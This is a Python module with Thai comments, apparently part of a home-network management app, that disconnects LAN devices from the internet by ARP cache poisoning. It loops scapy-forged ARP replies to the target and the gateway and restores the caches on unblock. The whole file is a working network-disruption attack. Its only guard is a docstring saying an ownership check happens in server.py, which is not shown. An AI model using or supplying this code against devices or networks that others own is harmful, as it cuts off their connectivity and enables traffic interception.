"""ตัดการเชื่อมต่ออินเทอร์เน็ตของอุปกรณ์ในวง LAN ด้วย ARP spoofing

**ใช้ได้เฉพาะอุปกรณ์ที่ผู้ใช้ทำเครื่องหมายว่า "ของฉัน" เท่านั้น** (เช็คที่ server.py ก่อนเรียกโมดูลนี้) —
การตัดเน็ตอุปกรณ์ของคนอื่นในเครือข่ายที่ไม่ได้เป็นเจ้าของ/ไม่มีสิทธิ์จัดการถือเป็นการรบกวนเครือข่ายผู้อื่น

หลักการ: ส่ง ARP reply ปลอมบอกอุปกรณ์เป้าหมายว่า "gateway อยู่ที่ MAC ของเรา" (ARP cache poisoning)
ทำให้ traffic ขาออกของมันถูกส่งมาที่เครื่องนี้แทนที่จะไปที่ router จริง แล้วเราไม่ forward ต่อ = ตัดเน็ต
(ส่งหลอก gateway ด้วยว่า "อุปกรณ์เป้าหมายอยู่ที่ MAC ของเรา" เพื่อตัด traffic ขาเข้าด้วยอีกทาง)
ต้องส่งซ้ำเป็นระยะเพราะ ARP cache ของอุปกรณ์จะหมดอายุแล้วถามใหม่ เมื่อเลิกบล็อกจะส่ง ARP ที่ถูกต้องกลับไปซ้ำ ๆ
เพื่อคืนค่า ARP cache ให้เร็วขึ้น (ไม่ต้องรอ timeout เอง)

ต้องมี Npcap ติดตั้งในเครื่อง (https://npcap.com) และมักต้องรันด้วยสิทธิ์ผู้ดูแลระบบ — ถ้าไม่มีจะใช้งานไม่ได้
"""
import threading
import time

SPOOF_INTERVAL = 2   # วินาที
RESTORE_COUNT = 5
RESTORE_GAP = 0.3


def available():
    """คืน (True, None) ถ้าพร้อมใช้งาน หรือ (False, เหตุผล) ถ้าไม่"""
    try:
        import scapy.all  # noqa: F401
    except ImportError:
        return False, "ต้องติดตั้งไลบรารี scapy ก่อน (pip install scapy)"
    try:
        from scapy.arch.windows import get_windows_if_list
        if not get_windows_if_list():
            return False, "ไม่พบ Npcap — ติดตั้งจาก https://npcap.com แล้วเปิดโปรแกรมใหม่"
    except ImportError:
        pass  # ไม่ใช่ Windows หรือ scapy รุ่นที่ไม่มีโมดูลนี้ — ปล่อยให้ลองจริงตอน block()
    except Exception as e:
        return False, f"ตรวจ Npcap ไม่สำเร็จ: {e}"
    return True, None


class NetBlocker:
    """จัดการ ARP spoof ของอุปกรณ์ที่ถูกบล็อก — ต้องรันด้วยสิทธิ์ผู้ดูแลระบบ และมี Npcap ติดตั้งไว้"""

    def __init__(self, gateway_ip_fn, arp_fn):
        self.gateway_ip_fn = gateway_ip_fn  # () -> gateway IP หรือ None
        self.arp_fn = arp_fn                # (ip) -> MAC หรือ None (ขอ MAC จริงด้วย ARP request ปกติ ไม่ต้องใช้ scapy)
        self.lock = threading.Lock()
        self.blocked = {}   # mac -> {"ip", "started", "stop": Event, "thread"}

    def status(self):
        with self.lock:
            return {mac: {"ip": b["ip"], "started": b["started"]} for mac, b in self.blocked.items()}

    def is_blocked(self, mac):
        with self.lock:
            return mac in self.blocked

    def block(self, mac, ip):
        """เริ่มตัดเน็ตอุปกรณ์ mac/ip — คืน False ถ้าบล็อกอยู่แล้ว, raise RuntimeError ถ้าใช้งานไม่ได้"""
        ok, reason = available()
        if not ok:
            raise RuntimeError(reason)
        gw_ip = self.gateway_ip_fn()
        if not gw_ip:
            raise RuntimeError("หา IP ของ router (gateway) ไม่เจอ")
        my_mac = self._my_mac()
        if not my_mac:
            raise RuntimeError("หา MAC ของเครื่องนี้ไม่เจอ (เช็คว่าติดตั้ง Npcap และรันด้วยสิทธิ์ผู้ดูแลระบบแล้ว)")
        with self.lock:
            if mac in self.blocked:
                return False
            stop = threading.Event()
            self.blocked[mac] = {"ip": ip, "started": int(time.time()), "stop": stop, "thread": None}
        t = threading.Thread(target=self._spoof_loop, args=(mac, ip, gw_ip, my_mac, stop),
                              daemon=True, name=f"netblock-{mac}")
        with self.lock:
            self.blocked[mac]["thread"] = t
        t.start()
        return True

    def unblock(self, mac):
        """เลิกบล็อกและคืนค่า ARP cache ที่ถูกต้องให้ — คืน False ถ้าไม่ได้บล็อกอยู่"""
        with self.lock:
            b = self.blocked.pop(mac, None)
        if not b:
            return False
        b["stop"].set()
        if b["thread"]:
            b["thread"].join(timeout=5)
        self._restore(mac, b["ip"])
        return True

    def stop_all(self):
        """เรียกตอนปิดโปรแกรม — คืนค่า ARP ของทุกอุปกรณ์ที่บล็อกอยู่ก่อนออก ไม่ให้ค้างสถานะเน็ตหลุด"""
        for mac in list(self.blocked):
            try:
                self.unblock(mac)
            except Exception as e:
                print(f"[netblock] stop_all {mac}: {type(e).__name__}: {e}", flush=True)

    @staticmethod
    def _my_mac():
        try:
            from scapy.all import conf, get_if_hwaddr
            return get_if_hwaddr(conf.iface)
        except Exception:
            return None

    def _spoof_loop(self, mac, ip, gw_ip, my_mac, stop):
        try:
            from scapy.all import ARP, Ether, sendp
        except ImportError:
            return
        to_target = Ether(src=my_mac, dst=mac) / ARP(op=2, hwsrc=my_mac, psrc=gw_ip, hwdst=mac, pdst=ip)
        to_gw = Ether(src=my_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, hwsrc=my_mac, psrc=ip, pdst=gw_ip)
        while not stop.is_set():
            try:
                sendp(to_target, verbose=False)
                sendp(to_gw, verbose=False)
            except Exception as e:
                print(f"[netblock] spoof {mac}: {type(e).__name__}: {e}", flush=True)
                break
            stop.wait(SPOOF_INTERVAL)

    def _restore(self, mac, ip):
        try:
            from scapy.all import ARP, Ether, sendp
        except ImportError:
            return
        try:
            my_mac = self._my_mac()
            gw_ip = self.gateway_ip_fn()
            gw_mac = self.arp_fn(gw_ip) if gw_ip else None
            for _ in range(RESTORE_COUNT):
                if gw_ip and gw_mac:
                    sendp(Ether(src=my_mac, dst=mac) / ARP(op=2, hwsrc=gw_mac, psrc=gw_ip, hwdst=mac, pdst=ip), verbose=False)
                if gw_ip:
                    sendp(Ether(src=my_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, hwsrc=mac, psrc=ip, pdst=gw_ip), verbose=False)
                time.sleep(RESTORE_GAP)
        except Exception as e:
            print(f"[netblock] restore {mac}: {type(e).__name__}: {e}", flush=True)
